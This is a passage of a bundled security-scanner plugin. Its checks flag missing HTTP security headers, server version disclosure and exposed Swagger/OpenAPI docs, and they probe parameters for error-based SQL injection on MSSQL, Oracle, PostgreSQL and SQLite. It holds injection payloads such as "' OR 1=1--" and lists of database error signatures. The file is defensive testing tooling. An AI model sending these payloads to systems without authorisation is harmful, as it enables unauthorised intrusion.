      description: "Replays a protected identity-backed request after logout",
      type: "active",
      tags: [Tags.SESSION, Tags.AUTH],
      severities: [Severity.HIGH],
      aggressivity: { minRequests: 3, maxRequests: 3 },
      requiredCapabilities: ["identity"]
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});

// packages/backend/src/checks/security-headers-missing/index.ts
var HEADER_CHECKS = [
  {
    header: "strict-transport-security",
    severity: Severity.MEDIUM,
    name: "Missing Strict-Transport-Security (HSTS)",
    description: "The response does not include the `Strict-Transport-Security` header. Without HSTS, the browser may allow insecure HTTP connections, making the application vulnerable to protocol downgrade and man-in-the-middle attacks."
  },
  {
    header: "x-content-type-options",
    severity: Severity.LOW,
    name: "Missing or Incorrect X-Content-Type-Options",
    description: "The response does not include `X-Content-Type-Options: nosniff`. Without this header, browsers may MIME-sniff responses, potentially interpreting non-executable content as executable, leading to XSS or other attacks.",
    validate: (value) => value.toLowerCase().trim() === "nosniff"
  },
  {
    header: "referrer-policy",
    severity: Severity.INFO,
    name: "Missing Referrer-Policy",
    description: "The response does not include the `Referrer-Policy` header. Without a restrictive referrer policy, sensitive URL information (tokens, paths) may leak to third-party sites."
  },
  {
    header: "permissions-policy",
    severity: Severity.INFO,
    name: "Missing Permissions-Policy",
    description: "The response does not include the `Permissions-Policy` header. This header restricts which browser features (camera, microphone, geolocation) can be used by the page and embedded iframes."
  }
];
var security_headers_missing_default = defineCheck(({ step }) => {
  step("checkHeaders", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const contentType = response.getHeader("content-type")?.[0]?.toLowerCase();
    if (contentType !== void 0 && !contentType.includes("text/html")) {
      return done({ state });
    }
    const findings = [];
    for (const check of HEADER_CHECKS) {
      const values = response.getHeader(check.header);
      const value = values?.[0];
      if (value === void 0) {
        findings.push({
          name: check.name,
          description: check.description,
          severity: check.severity,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      } else if (check.validate && !check.validate(value)) {
        findings.push({
          name: check.name,
          description: check.description,
          severity: check.severity,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      }
    }
    const xFrameOptions = response.getHeader("x-frame-options")?.[0];
    const csp = response.getHeader("content-security-policy")?.[0];
    const hasFrameAncestors = csp !== void 0 && csp.toLowerCase().includes("frame-ancestors");
    if (xFrameOptions === void 0 && !hasFrameAncestors) {
      findings.push({
        name: "Missing X-Frame-Options",
        description: "The response does not include `X-Frame-Options` and no CSP `frame-ancestors` directive was found. The page may be embeddable in iframes, allowing clickjacking attacks.",
        severity: Severity.LOW,
        correlation: {
          requestID: request.getId(),
          locations: []
        }
      });
    }
    const xssProtection = response.getHeader("x-xss-protection")?.[0];
    if (xssProtection === void 0 || xssProtection.trim() === "0") {
      findings.push({
        name: "Missing or Disabled X-XSS-Protection",
        description: "The response does not include the `X-XSS-Protection` header or it is set to `0`. While modern browsers have deprecated this header, its absence may indicate outdated security posture.",
        severity: Severity.INFO,
        correlation: {
          requestID: request.getId(),
          locations: []
        }
      });
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "security-headers-missing",
      name: "Missing Security Headers",
      description: "Detects missing security headers such as HSTS, X-Content-Type-Options, X-Frame-Options, Referrer-Policy, and Permissions-Policy",
      type: "passive",
      tags: [Tags.SECURITY_HEADERS],
      severities: [Severity.MEDIUM, Severity.LOW, Severity.INFO],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/server-version-disclosure/index.ts
var VERSION_HEADERS = [
  "server",
  "x-powered-by",
  "x-aspnet-version",
  "x-aspnetmvc-version",
  "x-generator",
  "x-drupal-cache"
];
var VERSION_PATTERN = /\d+\.\d+/;
var server_version_disclosure_default = defineCheck(({ step }) => {
  step("checkHeaders", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const findings = [];
    for (const headerName of VERSION_HEADERS) {
      const values = response.getHeader(headerName);
      const value = values?.[0];
      if (value !== void 0 && VERSION_PATTERN.test(value)) {
        findings.push({
          name: `Server Version Disclosed in '${headerName}'`,
          description: `The response header \`${headerName}\` discloses version information: \`${value}\`. Exposing server software versions aids attackers in identifying known vulnerabilities for the specific version.

**Header:** \`${headerName}: ${value}\``,
          severity: Severity.INFO,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "server-version-disclosure",
      name: "Server Version Disclosure",
      description: "Detects server software version information leaked through response headers",
      type: "passive",
      tags: [Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/sqli-mssql-error/index.ts
var PAYLOADS2 = ["'", '"', "; WAITFOR DELAY '0:0:0'--"];
var SIGNATURES = [
  "Unclosed quotation mark",
  "Microsoft OLE DB Provider for SQL Server",
  "Incorrect syntax near",
  "ODBC SQL Server Driver",
  "SQLServer JDBC Driver",
  "com.microsoft.sqlserver.jdbc"
];
var SIGNATURE_PATTERNS = [
  /Procedure or function.*expects parameter/
];
var sqli_mssql_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS2.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS2[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "MSSQL Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to MSSQL error-based SQL injection. The application returned an MSSQL error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
        for (const pattern of SIGNATURE_PATTERNS) {
          if (pattern.test(responseBody)) {
            return done({
              findings: [
                {
                  name: "MSSQL Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to MSSQL error-based SQL injection. The application returned an MSSQL error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "mssql-error-based-sqli",
      name: "MSSQL Error-Based SQL Injection",
      description: "Detects MSSQL-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS2.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/sqli-oracle-error/index.ts
var PAYLOADS3 = ["'", '"', "' OR 1=1--"];
var SIGNATURES2 = [
  "ORA-00933",
  "ORA-01756",
  "ORA-06512",
  "Oracle error",
  "quoted string not properly terminated"
];
var SIGNATURE_PATTERNS2 = [
  /Oracle.*Driver/,
  /java\.sql\.SQLException.*Oracle/
];
var sqli_oracle_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS3.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS3[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES2) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "Oracle Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to Oracle error-based SQL injection. The application returned an Oracle error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
        for (const pattern of SIGNATURE_PATTERNS2) {
          if (pattern.test(responseBody)) {
            return done({
              findings: [
                {
                  name: "Oracle Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to Oracle error-based SQL injection.

**Payload used:**
\`\`\`
${testValue}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "oracle-error-based-sqli",
      name: "Oracle Error-Based SQL Injection",
      description: "Detects Oracle-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS3.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/sqli-postgres-error/index.ts
var PAYLOADS4 = ["'", '"', "\\", "' OR 1=1--"];
var SIGNATURES3 = [
  "ERROR:  syntax error at or near",
  "unterminated quoted string",
  "pg_query()",
  "pg_exec()",
  "pg_num_rows()",
  "PostgreSQL query failed",
  "PSQLException",
  "org.postgresql.util"
];
var sqli_postgres_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS4.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS4[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES3) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "PostgreSQL Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to PostgreSQL error-based SQL injection. The application returned a PostgreSQL error message, indicating that user input is not properly sanitized.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "postgres-error-based-sqli",
      name: "PostgreSQL Error-Based SQL Injection",
      description: "Detects PostgreSQL-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS4.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/sqli-sqlite-error/index.ts
var PAYLOADS5 = ["'", '"', "' OR 1=1--"];
var SIGNATURES4 = [
  "SQLITE_ERROR",
  "SQLite3::",
  "sqlite3.OperationalError",
  "unrecognized token"
];
var SIGNATURE_PATTERNS3 = [
  /near ".*": syntax error/,
  /SQLite.*error/i
];
var sqli_sqlite_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS5.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS5[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES4) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "SQLite Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to SQLite error-based SQL injection. The application returned a SQLite error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
        for (const pattern of SIGNATURE_PATTERNS3) {
          if (pattern.test(responseBody)) {
            return done({
              findings: [
                {
                  name: "SQLite Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to SQLite error-based SQL injection.

**Payload used:**
\`\`\`
${testValue}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "sqlite-error-based-sqli",
      name: "SQLite Error-Based SQL Injection",
      description: "Detects SQLite-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS5.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/swagger-exposure/index.ts
var API_DOC_PATHS = [
  "/swagger.json",
  "/swagger/v1/swagger.json",
  "/swagger/v2/swagger.json",
  "/swagger-ui.html",
  "/api-docs",
  "/v2/api-docs",
  "/v3/api-docs",
  "/openapi.json",
  "/openapi.yaml",
  "/.well-known/openapi",
  "/docs",
  "/redoc",
  "/api/docs",
  "/api/swagger.json",
  "/api/openapi.json"
];
var API_DOC_SIGNATURES = [
  '"swagger"',
  '"openapi"',
  '"paths"',
  '"info"',
  "swagger-ui",
  "redoc"
];
function looksLikeApiDocs(body) {
  const lower = body.toLowerCase();
  let matches = 0;
  for (const sig of API_DOC_SIGNATURES) {
    if (lower.includes(sig.toLowerCase())) {
      matches++;
    }
  }
  return matches >= 2;
}
var swagger_exposure_default = defineCheck(({ step }) => {
  step("prepare", (state, context) => {
    const { request } = context.target;
    const url = new URL(request.getUrl());
    const baseUrl = `${url.protocol}//${url.host}`;
    return continueWith({
      nextStep: "probe",
      state: {
        pathsToTest: [...API_DOC_PATHS],
        baseUrl
      }
    });
  });
  step("probe", async (state, context) => {
    if (state.pathsToTest.length === 0) {
      return done({ state });
    }
    const [currentPath, ...remaining] = state.pathsToTest;
    if (currentPath === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setMethod("GET");
      spec.setPath(currentPath);
      const { request: testRequest, response: testResponse } = await context.sdk.requests.send(spec);
      if (testResponse !== void 0) {
        const status = testResponse.getCode();
        if (status >= 200 && status < 300) {
          const body = testResponse.getBody()?.toText();
          if (body !== void 0 && looksLikeApiDocs(body)) {
            return done({
              findings: [
                {
                  name: `API Documentation Exposed at ${currentPath}`,
                  description: `The endpoint \`${currentPath}\` exposes API documentation (Swagger/OpenAPI/Redoc). This provides attackers with a complete map of API endpoints, parameters, and expected data types.

**URL:** \`${state.baseUrl}${currentPath}\`
**Status:** \`${status}\``,
                  severity: Severity.LOW,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state: { ...state, pathsToTest: remaining }
            });
          }
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "probe",
      state: { ...state, pathsToTest: remaining }
    });
  });
  return {
    metadata: {
      id: "swagger-exposure",
      name: "API Documentation Exposure",
      description: "Probes for exposed Swagger, OpenAPI, and Redoc API documentation endpoints",
      type: "active",
      tags: [Tags.INFORMATION_DISCLOSURE, Tags.ATTACK_SURFACE],
      severities: [Severity.LOW],
      aggressivity: {
        minRequests: 1,
        maxRequests: API_DOC_PATHS.length
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({
      pathsToTest: [],
      baseUrl: ""
    })
  };
});

// packages/backend/src/services/highlight.ts
var SEVERITY_BY_STATUS = {
  exploitable: Severity.CRITICAL,
  validated: Severity.HIGH,
  suspected: Severity.MEDIUM,
  inconclusive: Severity.LOW
};
var emittedByProject = /* @__PURE__ */ new Map();
var MAX_HIGHLIGHTS_PER_PROJECT = 500;
function remember(projectID, dedupeKey) {
  const emitted = emittedByProject.get(projectID) ?? /* @__PURE__ */ new Set();
  if (emitted.size >= MAX_HIGHLIGHTS_PER_PROJECT) {
    const oldest = emitted.values().next().value;
    if (oldest) emitted.delete(oldest);
  }
  emitted.add(dedupeKey);
  emittedByProject.set(projectID, emitted);
}
async function highlightRequest(input) {
  const requestID = input.request.getId();
  const project = await input.sdk.projects.getCurrent();
  const projectID = project?.getId() ?? "default";
  const dedupeKey = `highlight|${requestID}|${input.checkID}|${input.validationStatus}`;
  if (emittedByProject.get(projectID)?.has(dedupeKey)) return;
  const stored = {
    id: createPrefixedRandomId("find-"),
    name: `[HIGHLIGHT] ${input.title}`,
    description: [
      `Request highlighted by \`${input.checkID}\` as \`${input.validationStatus}\`.`,
      "Review the correlated request in the HTTP History (highlighted row).",
      `Request ID: ${requestID}`
    ].join("\n"),
    severity: SEVERITY_BY_STATUS[input.validationStatus] ?? Severity.INFO,
    validationStatus: input.validationStatus,
    checkID: input.checkID,
    sessionID: "highlight",
    requestID,
    host: typeof input.request.getHost === "function" ? input.request.getHost() : void 0,
    path: typeof input.request.getPath === "function" ? input.request.getPath() : void 0,
    detectedAt: Date.now()
  };
  FindingsStore.get().add(stored);
  await input.sdk.findings.create({
    title: `[HIGHLIGHT] ${input.title}`,
    description: [
      "This entry records a visual highlight in the HTTP History.",
      `Check: ${input.checkID}`,
      `Evidence status: ${input.validationStatus}`,
      "Validation status: informational",
      `Request ID: ${requestID}`
    ].join("\n"),
    reporter: "OffensIA Highlight",
    request: input.request,
    dedupeKey,
    validationStatus: "informational"
  });
  const send = input.sdk.api.send;
  await send("highlight", {
    requestID,
    checkID: input.checkID,
    title: input.title,
    validationStatus: input.validationStatus,
    color: input.color
  });
  remember(projectID, dedupeKey);
}

// node_modules/.pnpm/fflate@0.8.2/node_modules/fflate/esm/browser.js
var u8 = Uint8Array;
var u16 = Uint16Array;
var i32 = Int32Array;
var fleb = new u8([
  0,
  0,
  0,
  0,
  0,
  0,
  0,
  0,
  1,
  1,
  1,
  1,
  2,
  2,
  2,
  2,
  3,
  3,
  3,
  3,
  4,
  4,
  4,
  4,
  5,
  5,
  5,
  5,
  0,
  /* unused */
  0,
  0,
  /* impossible */
  0
]);
var fdeb = new u8([
  0,
  0,
  0,
  0,
  1,
  1,
  2,
  2,
  3,
  3,
  4,
  4,
  5,
  5,
  6,
  6,
  7,
  7,
  8,
  8,
  9,
  9,
  10,
  10,
  11,
  11,
  12,
  12,
  13,
  13,
  /* unused */
  0,
  0
]);
var clim = new u8([16, 17, 18, 0, 8, 7, 9, 6, 10, 5, 11, 4, 12, 3, 13, 2, 14, 1, 15]);
var freb = function(eb, start) {
  var b = new u16(31);
  for (var i = 0; i < 31; ++i) {
    b[i] = start += 1 << eb[i - 1];
  }
  var r = new i32(b[30]);
  for (var i = 1; i < 30; ++i) {
    for (var j = b[i]; j < b[i + 1]; ++j) {
      r[j] = j - b[i] << 5 | i;
    }
  }
  return { b, r };
};
var _a = freb(fleb, 2);
var fl = _a.b;
var revfl = _a.r;
fl[28] = 258, revfl[258] = 28;
var _b = freb(fdeb, 0);
var fd = _b.b;
var revfd = _b.r;
var rev = new u16(32768);
for (i = 0; i < 32768; ++i) {
  x = (i & 43690) >> 1 | (i & 21845) << 1;
  x = (x & 52428) >> 2 | (x & 13107) << 2;
  x = (x & 61680) >> 4 | (x & 3855) << 4;
  rev[i] = ((x & 65280) >> 8 | (x & 255) << 8) >> 1;
}
var x;
var i;
var hMap = function(cd, mb, r) {
  var s = cd.length;
  var i = 0;
  var l = new u16(mb);
  for (; i < s; ++i) {
    if (cd[i])
      ++l[cd[i] - 1];
  }
  var le = new u16(mb);
  for (i = 1; i < mb; ++i) {
    le[i] = le[i - 1] + l[i - 1] << 1;
  }
  var co;
  if (r) {
    co = new u16(1 << mb);
    var rvb = 15 - mb;
    for (i = 0; i < s; ++i) {
      if (cd[i]) {
        var sv = i << 4 | cd[i];
        var r_1 = mb - cd[i];
        var v = le[cd[i] - 1]++ << r_1;
        for (var m = v | (1 << r_1) - 1; v <= m; ++v) {
          co[rev[v] >> rvb] = sv;
        }
      }
    }
  } else {
    co = new u16(s);
    for (i = 0; i < s; ++i) {
      if (cd[i]) {
        co[i] = rev[le[cd[i] - 1]++] >> 15 - cd[i];
      }
    }
  }
  return co;
};
var flt = new u8(288);
for (i = 0; i < 144; ++i)
  flt[i] = 8;
var i;
for (i = 144; i < 256; ++i)
  flt[i] = 9;
var i;
for (i = 256; i < 280; ++i)
  flt[i] = 7;
var i;
for (i = 280; i < 288; ++i)
  flt[i] = 8;
var i;
var fdt = new u8(32);
for (i = 0; i < 32; ++i)
  fdt[i] = 5;
var i;
var flm = /* @__PURE__ */ hMap(flt, 9, 0);
var flrm = /* @__PURE__ */ hMap(flt, 9, 1);
var fdm = /* @__PURE__ */ hMap(fdt, 5, 0);
var fdrm = /* @__PURE__ */ hMap(fdt, 5, 1);
var max = function(a) {
  var m = a[0];
  for (var i = 1; i < a.length; ++i) {
    if (a[i] > m)
      m = a[i];
  }
  return m;
};
var bits = function(d, p, m) {
  var o = p / 8 | 0;
  return (d[o] | d[o + 1] << 8) >> (p & 7) & m;
};
var bits16 = function(d, p) {
  var o = p / 8 | 0;
  return (d[o] | d[o + 1] << 8 | d[o + 2] << 16) >> (p & 7);
};
var shft = function(p) {
  return (p + 7) / 8 | 0;
};
var slc = function(v, s, e) {
  if (s == null || s < 0)
    s = 0;
  if (e == null || e > v.length)
    e = v.length;
  return new u8(v.subarray(s, e));
};
var ec = [
  "unexpected EOF",
  "invalid block type",
  "invalid length/literal",
  "invalid distance",
  "stream finished",
  "no stream handler",
  ,
  "no callback",
  "invalid UTF-8 data",
  "extra field too long",
  "date not in range 1980-2099",
  "filename too long",
  "stream finishing",
  "invalid zip data"
  // determined by unknown compression method
];
var err = function(ind, msg, nt) {
  var e = new Error(msg || ec[ind]);
  e.code = ind;
  if (Error.captureStackTrace)
    Error.captureStackTrace(e, err);
  if (!nt)
    throw e;
  return e;
};
var inflt = function(dat, st, buf, dict) {
  var sl = dat.length, dl = dict ? dict.length : 0;
  if (!sl || st.f && !st.l)
    return buf || new u8(0);
  var noBuf = !buf;
  var resize = noBuf || st.i != 2;
  var noSt = st.i;
  if (noBuf)
    buf = new u8(sl * 3);
  var cbuf = function(l2) {
    var bl = buf.length;
    if (l2 > bl) {
      var nbuf = new u8(Math.max(bl * 2, l2));
      nbuf.set(buf);
      buf = nbuf;
    }
  };
  var final = st.f || 0, pos = st.p || 0, bt = st.b || 0, lm = st.l, dm = st.d, lbt = st.m, dbt = st.n;
  var tbts = sl * 8;
  do {
    if (!lm) {
      final = bits(dat, pos, 1);
      var type = bits(dat, pos + 1, 3);
      pos += 3;
      if (!type) {
        var s = shft(pos) + 4, l = dat[s - 4] | dat[s - 3] << 8, t = s + l;
        if (t > sl) {
          if (noSt)
            err(0);
          break;
        }
        if (resize)
          cbuf(bt + l);
        buf.set(dat.subarray(s, t), bt);
        st.b = bt += l, st.p = pos = t * 8, st.f = final;
        continue;
      } else if (type == 1)
        lm = flrm, dm = fdrm, lbt = 9, dbt = 5;
      else if (type == 2) {
        var hLit = bits(dat, pos, 31) + 257, hcLen = bits(dat, pos + 10, 15) + 4;
        var tl = hLit + bits(dat, pos + 5, 31) + 1;
        pos += 14;
        var ldt = new u8(tl);
        var clt = new u8(19);
        for (var i = 0; i < hcLen; ++i) {
          clt[clim[i]] = bits(dat, pos + i * 3, 7);
        }
        pos += hcLen * 3;
        var clb = max(clt), clbmsk = (1 << clb) - 1;
        var clm = hMap(clt, clb, 1);
        for (var i = 0; i < tl; ) {
          var r = clm[bits(dat, pos, clbmsk)];
          pos += r & 15;
          var s = r >> 4;
          if (s < 16) {
            ldt[i++] = s;
          } else {
            var c = 0, n = 0;
            if (s == 16)
              n = 3 + bits(dat, pos, 3), pos += 2, c = ldt[i - 1];
            else if (s == 17)
              n = 3 + bits(dat, pos, 7), pos += 3;
            else if (s == 18)
              n = 11 + bits(dat, pos, 127), pos += 7;
            while (n--)
              ldt[i++] = c;
          }
        }
        var lt = ldt.subarray(0, hLit), dt = ldt.subarray(hLit);
        lbt = max(lt);
        dbt = max(dt);
        lm = hMap(lt, lbt, 1);
        dm = hMap(dt, dbt, 1);
      } else
        err(1);
      if (pos > tbts) {
        if (noSt)
          err(0);
        break;
      }
    }
    if (resize)
      cbuf(bt + 131072);
    var lms = (1 << lbt) - 1, dms = (1 << dbt) - 1;
    var lpos = pos;
    for (; ; lpos = pos) {
      var c = lm[bits16(dat, pos) & lms], sym = c >> 4;
